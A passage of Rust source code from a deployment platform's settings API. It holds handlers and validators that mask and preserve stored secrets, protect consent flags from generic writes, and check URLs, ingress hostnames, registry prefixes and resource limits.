fn self_update_error_to_problem(error: temps_core::SelfUpdateError) -> Problem {
    use temps_core::{SelfUpdateBlocker, SelfUpdateError};
    let status = match error {
        // These describe current state the caller can change (a flag, a
        // setting, a running attempt) rather than a malformed request.
        SelfUpdateError::Unavailable { .. } | SelfUpdateError::AlreadyRunning { .. } => {
            StatusCode::CONFLICT
        }
        // A bad argument, not a state of the install.
        SelfUpdateError::InvalidVersion { .. } => StatusCode::BAD_REQUEST,
    };
    let Some(blocker) = error.blocker() else {
        return ErrorBuilder::new(status)
            .title("Invalid Version")
            .detail(error.to_string())
            .build();
    };
    let title = match blocker {
        SelfUpdateBlocker::DisabledByFlag
        | SelfUpdateBlocker::DisabledByHostPolicy
        | SelfUpdateBlocker::DisabledBySetting => "Self-Update Disabled",
        SelfUpdateBlocker::InProgress => "Update Already Running",
        SelfUpdateBlocker::NotSupported => "Self-Update Not Supported Here",
        SelfUpdateBlocker::BinaryNotWritable => "Binary Not Writable",
        SelfUpdateBlocker::UnsupportedPlatform => "Unsupported Platform",
    };
    ErrorBuilder::new(status)
        .title(title)
        .detail(error.to_string())
        .value(
            "blocker",
            serde_json::to_value(blocker)
                .unwrap_or(serde_json::Value::Null)
                .as_str()
                .unwrap_or_default()
                .to_string(),
        )
        .build()
}

/// Get application settings
#[utoipa::path(
    tag = "Settings",
    get,
    path = "/settings",
    responses(
        (status = 200, description = "Application settings with masked sensitive fields", body = AppSettingsResponse),
        (status = 401, description = "Unauthorized"),
        (status = 500, description = "Internal server error")
    ),
    security(
        ("bearer_auth" = [])
    )
)]
async fn get_settings(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsRead);

    let (settings_result, policies_result, monitored_services_result, cluster_network_result) = tokio::join!(
        app_state.config_service.get_settings(),
        app_state.config_service.get_effective_telemetry_policies(),
        app_state.config_service.count_monitored_services(),
        app_state.config_service.get_cluster_network_state(),
    );

    match settings_result {
        Ok(settings) => {
            // Convert to response type that masks sensitive fields, then
            // reconcile the effective metrics store with the server's
            // ClickHouse env-var configuration so the UI shows the backend the
            // runtime actually uses (not just the DB toggle).
            let policies = policies_result.unwrap_or_else(|error| {
                tracing::warn!(
                    %error,
                    "Failed to read effective TimescaleDB policies; using configured values"
                );
                EffectiveTelemetryPolicies::default()
            });
            let monitored_services_count = monitored_services_result
                .inspect_err(|error| {
                    tracing::warn!(
                        %error,
                        "Failed to count monitored services; storage estimate is unavailable"
                    );
                })
                .ok();
            let cluster_network_state = cluster_network_result
                .inspect_err(|error| {
                    tracing::warn!(
                        %error,
                        "Failed to read cluster network state; CIDR controls are unavailable"
                    );
                })
                .ok();
            let revision = settings_revision(&settings);
            let response = AppSettingsResponse::from(settings)
                .with_revision(revision)
                .with_effective_store(app_state.config_service.is_clickhouse_enabled())
                .with_clickhouse_runtime_state(
                    app_state.config_service.is_clickhouse_enabled(),
                    app_state.config_service.clickhouse_compression(),
                    app_state.clickhouse_health.as_ref().map(|h| h.snapshot()),
                )
                .with_effective_timescale_state(policies, monitored_services_count)
                .with_cluster_network_state(cluster_network_state)
                .with_proxy_port(app_state.config_service.proxy_port());
            Ok(Json(response))
        }
        Err(e) => {
            tracing::error!("Failed to get settings: {}", e);
            Err(ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .type_("https://temps.sh/probs/settings-error")
                .title("Settings Error")
                .detail(format!("Failed to get settings: {}", e))
                .build())
        }
    }
}

/// Get current disk usage for the control-plane server
///
/// Returns live disk usage for the monitored path along with any disks that
/// meet or exceed the configured alert threshold. Read-only — does not send
/// notifications. Used by the dashboard to surface a low-disk-space warning.
#[utoipa::path(
    tag = "Settings",
    get,
    path = "/settings/disk-status",
    responses(
        (status = 200, description = "Current disk usage and threshold alerts", body = DiskSpaceCheckResult),
        (status = 401, description = "Unauthorized"),
        (status = 500, description = "Internal server error")
    ),
    security(
        ("bearer_auth" = [])
    )
)]
async fn get_disk_status(
    RequireAuth(auth): RequireAuth,
    State(app_state): State<Arc<SettingsState>>,
) -> Result<impl IntoResponse, Problem> {
    permission_guard!(auth, SettingsRead);

    let status = temps_config::disk_status::collect_disk_status(&app_state.config_service)
        .await
        .map_err(|e| {
            tracing::error!("Failed to collect disk status: {}", e);
            ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                .type_("https://temps.sh/probs/disk-status-error")
                .title("Disk Status Error")
                .detail(e.to_string())
                .build()
        })?;

    Ok(Json(status))
}

/// Restore settings fields that are recorded by the system itself and must not
/// be writable through the public `PUT /settings` API, copying them from the
/// current DB state onto the incoming payload.
///
/// `console_version` (ADR-017 Phase 3) and `serve_profile` (ADR-134): a
/// starting console process records its binary version, so a sibling `temps
/// proxy` can warn on version skew, and its profile, so that proxy knows
/// whether it may wake local containers. The GET response never carries them, so without this an operator
/// round-trip would either spoof them or silently wipe them (`#[serde(default)]` →
/// `None`). Kept as a small pure helper so the invariant is unit-testable.
fn preserve_self_recorded_fields(incoming: &mut AppSettings, current: &AppSettings) {
    incoming.console_version = current.console_version.clone();
    incoming.serve_profile = current.serve_profile.clone();
}

/// Keep security-relevant settings the client did not mention.
///
/// The settings PUT replaces the whole document and `AppSettings` deserializes
/// with `#[serde(default)]`, so a field a client omits is indistinguishable
/// from one it reset. That is harmless for presentation settings and dangerous
/// for `self_update`: an operator who deliberately forbade console updates
/// would have that silently undone by any unrelated save from a client built
/// before the field existed — including a published CLI, or a stale browser
/// tab. Absence therefore means "leave it alone", and only an explicit value
/// changes it.
fn preserve_omitted_security_fields(incoming: &mut AppSettings, current: &AppSettings) {
    if incoming.self_update.is_none() {
        incoming.self_update = current.self_update.clone();
    }
    if incoming.expose_platform_identity.is_none() {
        incoming.expose_platform_identity = current.expose_platform_identity;
    }
    if incoming.trust_loopback_forwarded_ip.is_none() {
        incoming.trust_loopback_forwarded_ip = current.trust_loopback_forwarded_ip;
    }
}

/// Restore every value the GET response masks or elides, so a client that
/// round-trips `GET /settings` into `PUT /settings` never overwrites a stored
/// secret with its mask (`"******"`), an empty string, or nothing.
///
/// Omitted keys are already refilled from the stored document by
/// [`fill_omitted_settings`]; this covers what that merge cannot: masks the
/// client echoes back as values, and fields the PUT must never change at all
/// (the cluster CA is only rotated through its dedicated endpoint).
fn preserve_masked_secrets(
    incoming: &mut AppSettings,
    current: &AppSettings,
    node_failover_sent: bool,
) {
    let is_mask_or_blank =
        |value: Option<&str>| value.is_none_or(|v| v.is_empty() || v == "******");

    if incoming.dns_provider.cloudflare_api_key.as_deref() == Some("******") {
        incoming.dns_provider.cloudflare_api_key = current.dns_provider.cloudflare_api_key.clone();
    }
    if incoming.docker_registry.password.as_deref() == Some("******") {
        incoming.docker_registry.password = current.docker_registry.password.clone();
    }
    // Legacy flat agent-sandbox credential.
    if is_mask_or_blank(incoming.agent_sandbox.api_key_encrypted.as_deref()) {
        incoming.agent_sandbox.api_key_encrypted = current.agent_sandbox.api_key_encrypted.clone();
    }
    // Sandbox placement nodes (ADR-048) are owned by
    // `PUT /sandboxes/placement`; `ConfigService` restores them from the
    // locked settings row on every generic save.
    if incoming.preview_gateway.shared_secret.is_empty() {
        incoming.preview_gateway.shared_secret = current.preview_gateway.shared_secret.clone();
    }
    incoming.multi_node.cluster_ca_cert_pem = current.multi_node.cluster_ca_cert_pem.clone();
    incoming.multi_node.cluster_ca_key_encrypted =
        current.multi_node.cluster_ca_key_encrypted.clone();
    // Owned by `temps serve --wg-endpoint`, not by the settings API.
    incoming.multi_node.wg_endpoint = current.multi_node.wg_endpoint.clone();
    if incoming.multi_node.join_token_hash.is_none() {
        incoming.multi_node.join_token_hash = current.multi_node.join_token_hash.clone();
    }
    // Keep the stored grace period (including a stored `null` = disabled)
    // unless the client actually sent the key. See `SettingsWritePresence`.
    if !node_failover_sent {
        incoming.multi_node.node_failover_after_secs = current.multi_node.node_failover_after_secs;
    }
    // The GET response reports the ClickHouse DSN only as `clickhouse_url_set`
    // because it can embed credentials.
    if incoming
        .monitoring
        .clickhouse_url
        .as_deref()
        .is_none_or(|url| url.trim().is_empty())
    {
        incoming.monitoring.clickhouse_url = current.monitoring.clickhouse_url.clone();
    }
}

/// Whether a `PUT /settings` body carries a registry password of its own, not
/// the mask the GET response shows for the stored one.
fn registry_password_sent(body: &serde_json::Value) -> bool {
    body.pointer("/docker_registry/password")
        .and_then(serde_json::Value::as_str)
        .is_some_and(|password| !password.is_empty() && password != "******")
}

/// A stored registry password belongs to the registry it was saved with. A
/// save that names another one gives the password again, like a change of a
/// login through `PATCH /registry-logins/{login_id}`; runs once the merged
/// document holds the stored password again.
fn require_password_for_another_registry(
    merged: &AppSettings,
    stored: &AppSettings,
    password_sent: bool,
) -> Result<(), Problem> {
    fn registry(settings: &AppSettings) -> String {
        let url = settings.docker_registry.registry_url.as_deref();
        url.unwrap_or_default()
            .trim()
            .trim_end_matches('/')
            .to_ascii_lowercase()
    }
    let keeps_password = !password_sent
        && merged
            .docker_registry
            .password
            .as_deref()
            .is_some_and(|password| !password.is_empty());
    if !keeps_password || registry(merged) == registry(stored) {
        return Ok(());
    }
    Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
        .title("Registry Password Needed")
        .detail(
            "docker_registry.registry_url names another registry, so docker_registry.password \
             must be given again: the stored one is only sent to the registry it was saved for. \
             Nothing was saved.",
        )
        .build())
}

fn discard_plugin_reporting_consent(body: &mut serde_json::Value) {
    if let Some(object) = body.as_object_mut() {
        object.remove("plugin_installation_reporting_enabled");
    }
}

/// Which of the operator-tuned `cloud.*` keys a `PUT /settings` body actually
/// carried.
///
/// `AppSettings` deserializes with `#[serde(default)]` at every level, so a body
/// that never mentions `cloud` produces a `CloudSettings::default()` that is —
/// once deserialization is done — indistinguishable from one where the client
/// spelled every default out. That is the whole bug this type exists to fix: the
/// console's own save has never sent a `cloud` block, so any unrelated settings
/// save silently reset the ADR-041 outbox ceiling and both ADR-042 spend guards
/// to their build-time defaults. Worse than the reset, an operator who had
/// *narrowed* the anomaly factor also had their next unrelated save refused with
/// a 403, because the guard authorization compares the incoming factor against
/// the stored one and an absent field reads as "widen it back to 5x".
///
/// Absence is therefore read off the wire, once, *before* the body becomes an
/// `AppSettings`. The obvious cheaper alternative — "if the value equals the
/// default, treat it as absent" — cannot work here: three of these four fields
/// have a non-sentinel default, so that rule makes the default unwritable. An
/// operator who narrowed the factor to 2x could never put it back to 5x, and one
/// who pointed `backend_url` at a staging Cloud could never point it home again.
///
/// An explicit `null` counts as **sent**: a client writing
/// `"telemetry_bulk_rate_limit_spans_per_sec": null` is asking to clear the
/// throttle, and honouring that is precisely why presence is tracked rather than
/// inferred from the value.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct CloudFieldsSent {
    backend_url: bool,
    telemetry_outbox_max_bytes: bool,
    telemetry_bulk_rate_limit_spans_per_sec: bool,
    telemetry_bulk_anomaly_factor: bool,
    /// Never written: it only shows which address of Cloud's the client read.
    supplied_external_url: bool,
    /// Likewise, for the preview domain.
    supplied_preview_domain: bool,
}

impl CloudFieldsSent {
    /// Read key presence from a raw settings document. A `cloud` member that is
    /// missing, or present but not an object, means the client sent none of
    /// these fields — a non-object is rejected moments later by deserialization
    /// anyway, so "sent nothing" is both true and the safe answer.
    fn from_settings_body(body: &serde_json::Value) -> Self {
        let Some(cloud) = body.get("cloud").and_then(serde_json::Value::as_object) else {
            return Self::default();
        };
        Self {
            backend_url: cloud.contains_key("backend_url"),
            telemetry_outbox_max_bytes: cloud.contains_key("telemetry_outbox_max_bytes"),
            telemetry_bulk_rate_limit_spans_per_sec: cloud
                .contains_key("telemetry_bulk_rate_limit_spans_per_sec"),
            telemetry_bulk_anomaly_factor: cloud.contains_key("telemetry_bulk_anomaly_factor"),
            supplied_external_url: cloud.contains_key("supplied_external_url"),
            supplied_preview_domain: cloud.contains_key("supplied_preview_domain"),
        }
    }
}

/// The presence-sensitive part of a `PUT /settings` body, as a typed view.
///
/// `PUT /settings` replaces the whole document and `#[serde(default)]` turns an
/// absent `multi_node.node_failover_after_secs` into `Some(300)`, so
/// `AppSettings` alone cannot tell "the client did not mention it" from "the
/// client wants the default". Without that distinction an older client saving
/// unrelated settings would silently reset a custom grace period — and turn an
/// explicit `null` (automatic failover disabled) back on.
///
/// The outer `Option` is presence, the inner one is the value: absent key ->
/// `None`, explicit `null` -> `Some(None)`, a number -> `Some(Some(n))`. A plain
/// `Option<Option<T>>` cannot express that — serde collapses `null` into the
/// outer `None` — hence [`deserialize_present`].
#[derive(Debug, Default, Deserialize)]
struct SettingsWritePresence {
    #[serde(default)]
    multi_node: Option<MultiNodeWritePresence>,
}

#[derive(Debug, Default, Deserialize)]
struct MultiNodeWritePresence {
    #[serde(default, deserialize_with = "deserialize_present")]
    node_failover_after_secs: Option<Option<u64>>,
}

/// Deserialize a field that was present on the wire, keeping `null` as
/// `Some(None)`. Only runs when the key exists; `#[serde(default)]` supplies
/// the outer `None` when it does not.
fn deserialize_present<'de, D, T>(deserializer: D) -> Result<Option<Option<T>>, D::Error>
where
    D: serde::Deserializer<'de>,
    T: Deserialize<'de>,
{
    Option::<T>::deserialize(deserializer).map(Some)
}

impl SettingsWritePresence {
    /// Read presence from a settings body. A body this view cannot read (a
    /// non-object `multi_node`, a non-numeric grace period) reports nothing as
    /// sent: the full `AppSettings` deserialization rejects that same body
    /// moments later, so "sent nothing" is both true and the safe answer.
    fn from_settings_body(body: &serde_json::Value) -> Self {
        Self::deserialize(body).unwrap_or_default()
    }

    /// Whether the client sent `multi_node.node_failover_after_secs` at all.
    /// An explicit `null` counts as sent.
    fn node_failover_after_secs_sent(&self) -> bool {
        self.multi_node
            .as_ref()
            .is_some_and(|multi_node| multi_node.node_failover_after_secs.is_some())
    }
}

/// Keep the parts of the `cloud` block a generic settings write must not change:
/// the export consent flags always, and every operator-tuned field the client
/// did not send.
///
/// Two rules, both consequences of `PUT /settings` replacing the whole document:
///
/// - **Consent is never writable through this endpoint.** Enabling a Cloud
///   export requires resource-specific permissions and goes through
///   `PATCH /cloud/features`; a generic settings write must not bypass those
///   guards even when it submits a complete `AppSettings`. Restored from the DB
///   unconditionally, whether the client sent it or not.
/// - **A field the client did not send keeps its stored value.** Applies to
///   `backend_url` and `telemetry_outbox_max_bytes` (ADR-041) and to both
///   bulk-activation guards (ADR-042 §3, §6.3). See [`CloudFieldsSent`] for why
///   "did not send" is read from the request body rather than inferred from the
///   deserialized value.
fn preserve_cloud_settings_not_sent_by_every_client(
    incoming: &mut AppSettings,
    current: &AppSettings,
    sent: CloudFieldsSent,
    revision_checked: bool,
) {
    incoming.cloud.telemetry_enabled = current.cloud.telemetry_enabled;
    incoming.cloud.backups_enabled = current.cloud.backups_enabled;
    incoming.cloud.notifications_enabled = current.cloud.notifications_enabled;
    // ADR-045 §5: same reasoning as the three consent flags above -- enabling
    // console access requires `PATCH /cloud/features` (and, on the
    // unattended bootstrap path, is set exactly once and audited there), so
    // a generic settings write must never be able to flip it either way.
    incoming.cloud.console_access_enabled = current.cloud.console_access_enabled;
    // ADR-045 Amendment 2: the once-only bootstrap marker is written only by
    // `grant_bootstrap_telemetry_consent`. A stale full snapshot writing it
    // back to `false` would let the next upgrade re-grant telemetry export
    // the operator has since turned off.
    incoming.cloud.telemetry_consent_bootstrapped = current.cloud.telemetry_consent_bootstrapped;
    // ADR-045 Amendment 3: what Temps Cloud supplied is recorded only by
    // `apply_cloud_external_url`. A request that could set it could pass the
    // operator's own address off as Cloud's, for Cloud to replace. What a
    // request carries only tells whether its document is older than Cloud's
    // last write, whose address it must then not put back.
    temps_config::rebase_on_cloud_external_url(incoming, current);
    // A client that shows neither what it read nor a revision may have read a
    // document from before Cloud's write, when the address was still unset. It
    // can set an address, but not clear Cloud's by carrying that back.
    let cloud_address = current.cloud.supplied_external_url.as_deref();
    if !sent.supplied_external_url
        && !revision_checked
        && cloud_address.is_some()
        && current.external_url.as_deref() == cloud_address
        && incoming
            .external_url
            .as_deref()
            .is_none_or(|url| url.trim().is_empty())
    {
        incoming.external_url = current.external_url.clone();
    }
    // The preview domain follows the same two rules. Its "unset" is the local
    // domain every client falls back to.
    temps_config::rebase_on_cloud_app_domain(incoming, current);
    if !sent.supplied_preview_domain
        && !revision_checked
        && current.cloud.supplied_preview_domain.as_deref() == Some(&current.preview_domain)
        && temps_config::is_unset_preview_domain(&incoming.preview_domain)
    {
        incoming.preview_domain = current.preview_domain.clone();
        temps_config::keep_certificate_contact(incoming, current);
    }

    if !sent.backend_url {
        incoming.cloud.backend_url = current.cloud.backend_url.clone();
    }
    if !sent.telemetry_outbox_max_bytes {
        incoming.cloud.telemetry_outbox_max_bytes = current.cloud.telemetry_outbox_max_bytes;
    }
    if !sent.telemetry_bulk_rate_limit_spans_per_sec {
        incoming.cloud.telemetry_bulk_rate_limit_spans_per_sec =
            current.cloud.telemetry_bulk_rate_limit_spans_per_sec;
    }
    if !sent.telemetry_bulk_anomaly_factor {
        incoming.cloud.telemetry_bulk_anomaly_factor = current.cloud.telemetry_bulk_anomaly_factor;
    }
}

/// Trim and validate an optional URL setting (`external_url`/`internal_url`).
/// A blank value (after trimming) means "unset" and is normalized to `None`
/// rather than rejected -- `external_url` previously validated the raw
/// `Some("")` a client sends for a cleared field and rejected it with
/// "must start with http:// or https://", which made every settings save
/// fail with a 400 on any instance that had never configured it. Kept as a
/// small pure helper (shared by both URL fields) so the two can't drift
/// apart again and the invariant is unit-testable.
/// Validate a submitted `public_ingress_url` (ADR-051 D1).
///
/// Blank clears the setting. A value identical to the stored one is passed
/// through, so an unrelated save never fails over a field the client did not
/// change (the rules may have tightened since it was stored). It is checked
/// against the preview domain only when this save changes the preview domain
/// (`stored_preview_domain` differs once both are normalized): a pair that
/// already collides was stored before the rule existed, or by a path that
/// does not check it, and refusing every later save over it would block
/// settings that have nothing to do with either field. That pair is reported
/// by `GET /settings/public-ingress` instead.
/// A new value must be a bare, internet-reachable origin outside the preview
/// domain's generated namespace, whose hostname no application uses: the
/// route table reserves it for the platform, and reserving a hostname that is
/// serving an application would take that application down without anyone
/// having asked for it.
///
/// "In use" is decided in two places, and both must agree the name is free:
///
/// - the stored domain records, exact or wildcard, which also cover a domain
///   attached to an environment that was never deployed;
/// - the route table, freshly loaded, which is the only place that knows the
///   names generated from an environment's subdomain, wildcard matches as
///   the proxy resolves them, stopped deployments and sleeping environments.
///
/// Without a route table there is no way to rule those out, so the change is
/// refused rather than accepted unchecked.
async fn validate_public_ingress_url(
    config_service: &ConfigService,
    route_table: Option<&dyn temps_core::route_table::RouteTableRefresher>,
    submitted: Option<String>,
    stored: Option<&str>,
    preview_domain: &str,
    stored_preview_domain: &str,
) -> Result<Option<String>, Problem> {
    let Some(raw) = submitted
        .map(|url| url.trim().to_string())
        .filter(|url| !url.is_empty())
    else {
        return Ok(None);
    };
    if stored.map(str::trim) == Some(raw.as_str()) {
        // Unchanged, so not re-validated — with one exception. When this save
        // moves the preview domain onto the stored ingress hostname, it
        // creates the same collision as moving the ingress hostname into it:
        // generated names and workspace previews would share a namespace with
        // the callback host. A preview domain this save did not change is not
        // that case: the pair was stored as it is, and is reported by the
        // public ingress status rather than blocking unrelated settings.
        let stored_host = url::Url::parse(&raw)
            .ok()
            .and_then(|url| url.host_str().map(str::to_string))
            .unwrap_or_default();
        let Some(conflict) =
            temps_config::public_ingress::preview_namespace_conflict(&stored_host, preview_domain)
        else {
            return Ok(Some(raw));
        };
        let preview_domain_changed =
            temps_config::public_ingress::normalize_preview_domain(preview_domain)
                != temps_config::public_ingress::normalize_preview_domain(stored_preview_domain);
        if preview_domain_changed {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .title("Preview Domain Conflicts With Public Ingress URL")
                .detail(format!(
                    "{conflict}. Change the public ingress URL first, or choose a preview \
                     domain that does not contain it."
                ))
                .value("field", "preview_domain")
                .build());
        }
        warn!(
            public_ingress_url = %raw,
            preview_domain = %preview_domain,
            %conflict,
            "Keeping a stored public ingress URL that collides with the unchanged preview \
             domain; GET /settings/public-ingress reports it until one of them is changed"
        );
        return Ok(Some(raw));
    }

    let normalized =
        temps_config::public_ingress::normalize_public_ingress_url(&raw, preview_domain).map_err(
            |e| {
                ErrorBuilder::new(StatusCode::BAD_REQUEST)
                    .title("Invalid Public Ingress URL")
                    .detail(e.to_string())
                    .value("field", "public_ingress_url")
                    .build()
            },
        )?;

    let host = url::Url::parse(&normalized)
        .ok()
        .and_then(|url| url.host_str().map(str::to_string))
        .unwrap_or_default();

    let in_use = |owner: &str| {
        ErrorBuilder::new(StatusCode::CONFLICT)
            .title("Public Ingress Hostname In Use")
            .detail(format!(
                "'{host}' is already used by {owner}. The public ingress hostname is \
                 reserved for Temps itself, so setting it would take that application \
                 offline. Choose a hostname no application uses, or remove the route first."
            ))
            .value("field", "public_ingress_url")
            .build()
    };
    let unverifiable = |why: String| {
        ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
            .title("Settings Save Aborted")
            .detail(format!(
                "Could not check whether '{host}' is already used by an application, so the \
                 public ingress URL was not saved: {why}"
            ))
            .build()
    };

    match config_service.hostname_claimed_by(&host).await {
        Ok(None) => {}
        Ok(Some(owner)) => return Err(in_use(owner)),
        Err(e) => {
            error!(
                "Could not check stored domains for public ingress hostname '{}': {}",
                host, e
            );
            return Err(unverifiable(e.to_string()));
        }
    }

    let Some(route_table) = route_table else {
        error!(
            "No route table is available to check public ingress hostname '{}'; refusing the change",
            host
        );
        return Err(unverifiable(
            "the route table is not available in this process".to_string(),
        ));
    };
    match route_table.application_serving_host(&host).await {
        Ok(None) => Ok(Some(normalized)),
        Ok(Some(owner)) => Err(in_use(&owner)),
        Err(e) => {
            error!(
                "Could not check the route table for public ingress hostname '{}': {}",
                host, e
            );
            Err(unverifiable(e.to_string()))
        }
    }
}

fn sanitize_optional_url(
    field_label: &str,
    url: Option<String>,
) -> Result<Option<String>, Problem> {
    let Some(raw) = url else {
        return Ok(None);
    };

    let trimmed = raw.trim().trim_end_matches('/').to_string();
    if trimmed.is_empty() {
        return Ok(None);
    }

    if !trimmed.starts_with("http://") && !trimmed.starts_with("https://") {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail(format!(
                "{field_label} URL must start with http:// or https://"
            ))
            .build());
    }
    if trimmed.contains('#') || trimmed.contains('?') {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail(format!(
                "{field_label} URL must not contain '#' or '?' characters"
            ))
            .build());
    }
    if url::Url::parse(&trimmed).is_err() {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail(format!("{field_label} URL is not a valid URL"))
            .build());
    }

    Ok(Some(trimmed))
}

/// Trim and validate `registry_mirror_prefix`, rejecting anything outside a
/// registry host+path's character set (alphanumerics, `.`, `-`, `_`, `:`,
/// `/`).
///
/// This is the write-time half of the injection defense: `qualify_with_registry_prefix`
/// (`temps-core::registry_prefix`) already refuses to splice a malformed
/// prefix into a Dockerfile at build time, but rejecting here means an
/// operator gets an immediate 400 explaining why, instead of the prefix
/// silently never applying to any build. Reuses `temps_core`'s allowlist
/// rather than re-deriving it, so the write-time check and the build-time
/// check can never drift apart.
fn sanitize_registry_mirror_prefix(prefix: Option<String>) -> Result<Option<String>, Problem> {
    let Some(raw) = prefix else {
        return Ok(None);
    };

    let trimmed = raw.trim().trim_end_matches('/').to_string();
    if trimmed.is_empty() {
        return Ok(None);
    }

    if !temps_core::registry_prefix::is_valid_registry_prefix(&trimmed) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Registry Mirror Prefix")
            .detail(
                "registry_mirror_prefix may only contain letters, digits, '.', '-', '_', ':' and '/'"
                    .to_string(),
            )
            .build());
    }

    Ok(Some(trimmed))
}

fn validate_observability_compression(
    compression: &ObservabilityCompressionSettings,
) -> Result<(), Problem> {
    if !(1..=720).contains(&compression.proxy_logs_after_hours) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail("observability_compression.proxy_logs_after_hours must be between 1 and 720")
            .build());
    }
    if !(1..=2160).contains(&compression.otel_spans_after_hours) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .detail("observability_compression.otel_spans_after_hours must be between 1 and 2160")
            .build());
    }
    Ok(())
}

/// Reject a chat turn timeout outside the supported range.
///
/// The runtime clamps on read, so an out-of-range value could never break the
/// chat — but storing one means the settings API echoes back a number that is
/// not what is in effect, and the form then shows the operator a limit that
/// isn't real. Rejecting keeps the stored value and the effective value the
/// same thing, which is the only way the page can be trusted.
fn validate_ai_chat_limits(limits: &AiChatLimitsSettings) -> Result<(), Problem> {
    let min = AiChatLimitsSettings::MIN_TURN_TIMEOUT_SECS;
    let max = AiChatLimitsSettings::MAX_TURN_TIMEOUT_SECS;
    if !(min..=max).contains(&limits.turn_timeout_secs) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Validation Error")
            .detail(format!(
                "ai_chat_limits.turn_timeout_secs must be between {min} and {max} seconds \
                 (got {})",
                limits.turn_timeout_secs
            ))
            .build());
    }
    Ok(())
}

fn validate_ai_workspace_file_limits(
    limits: &AiWorkspaceFileLimitsSettings,
) -> Result<(), Problem> {
    let invalid = [
        (
            "max_files_per_upload",
            u64::from(limits.max_files_per_upload),
            1,
            100,
        ),
        (
            "max_file_size_mb",
            u64::from(limits.max_file_size_mb),
            1,
            32,
        ),
        (
            "max_upload_size_mb",
            u64::from(limits.max_upload_size_mb),
            1,
            32,
        ),
        (
            "max_workspace_size_mb",
            u64::from(limits.max_workspace_size_mb),
            1,
            2_048,
        ),
        (
            "max_workspace_entries",
            u64::from(limits.max_workspace_entries),
            1,
            50_000,
        ),
        (
            "max_text_preview_kb",
            u64::from(limits.max_text_preview_kb),
            1,
            1_024,
        ),
        (
            "max_image_preview_size_mb",
            u64::from(limits.max_image_preview_size_mb),
            1,
            16,
        ),
        (
            "max_download_size_mb",
            u64::from(limits.max_download_size_mb),
            1,
            32,
        ),
    ]
    .into_iter()
    .find(|(_, value, min, max)| !(*min..=*max).contains(value));

    if let Some((name, value, min, max)) = invalid {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Validation Error")
            .detail(format!(
                "ai_workspace_file_limits.{name} must be between {min} and {max} (got {value})"
            ))
            .build());
    }
    if limits.max_file_size_mb > limits.max_upload_size_mb {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Validation Error")
            .detail("ai_workspace_file_limits.max_file_size_mb cannot exceed max_upload_size_mb")
            .build());
    }
    if limits.max_image_preview_size_mb > limits.max_download_size_mb {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Validation Error")
            .detail(
                "ai_workspace_file_limits.max_image_preview_size_mb cannot exceed max_download_size_mb",
            )
            .build());
    }
    Ok(())
}

/// Reject a request-timeout ceiling outside the supported range, or a
/// nonzero default timeout outside `1..=max`. `0` is accepted as the
/// explicit "no timeout" state — see the loop below.
///
/// The proxy already clamps a stored out-of-range ceiling on read
/// (`RequestTimeoutSettings::ceiling`) — but storing one anyway would mean
/// the settings API echoes back a ceiling that isn't actually enforced, and
/// the form would show the operator a limit that isn't real.
fn validate_request_timeouts(timeouts: &RequestTimeoutSettings) -> Result<(), Problem> {
    let min = RequestTimeoutSettings::MIN_CEILING_SECS;
    let max = RequestTimeoutSettings::MAX_CEILING_SECS;
    if !(min..=max).contains(&timeouts.max_request_timeout_seconds) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Validation Error")
            .detail(format!(
                "request_timeouts.max_request_timeout_seconds must be between {min} and {max} \
                 seconds (got {})",
                timeouts.max_request_timeout_seconds
            ))
            .build());
    }
    // `0` is the valid, default "no timeout" state for each traffic class —
    // opt-in only, so an existing app with no timeout configured keeps
    // working unchanged. A nonzero value must still be a sane duration.
    for (name, value) in [
        (
            "default_http_timeout_seconds",
            timeouts.default_http_timeout_seconds,
        ),
        (
            "default_sse_idle_timeout_seconds",
            timeouts.default_sse_idle_timeout_seconds,
        ),
        (
            "default_websocket_idle_timeout_seconds",
            timeouts.default_websocket_idle_timeout_seconds,
        ),
    ] {
        if value != 0 && !(1..=max).contains(&value) {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .title("Validation Error")
                .detail(format!(
                    "request_timeouts.{name} must be 0 (no timeout) or between 1 and {max} \
                     seconds (got {value})"
                ))
                .build());
        }
    }
    Ok(())
}

/// Operator ceilings for sandbox create requests. A ceiling below what the
/// runtime can enforce (a CPU quota that truncates to none, memory under
/// Docker's 6 MB floor) or a per-user cap of zero would make every create
/// fail, so the save is refused instead of storing a setting that only
/// breaks the next request.
fn validate_sandbox_limits(sandbox: &temps_config::AgentSandboxSettings) -> Result<(), Problem> {
    let reject = |detail: String| {
        Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Invalid Sandbox Limit")
            .detail(detail)
            .build())
    };
    if let Some(cpu) = sandbox.max_cpu_limit {
        if !cpu.is_finite() || cpu < 0.01 {
            return reject(format!(
                "agent_sandbox.max_cpu_limit must be at least 0.01 cores, or null for the built-in ceiling (got {cpu})"
            ));
        }
    }
    if let Some(memory) = sandbox.max_memory_limit_mb {
        if memory < 6 {
            return reject(format!(
                "agent_sandbox.max_memory_limit_mb must be at least 6 MB, or null for the built-in ceiling (got {memory})"
            ));
        }
    }
    if let Some(pids) = sandbox.max_pids_limit {
        if pids < 1 {
            return reject(format!(
                "agent_sandbox.max_pids_limit must be at least 1, or null for the built-in ceiling (got {pids})"
            ));
        }
    }
    if sandbox.max_sandboxes_per_user == Some(0) {
        return reject(
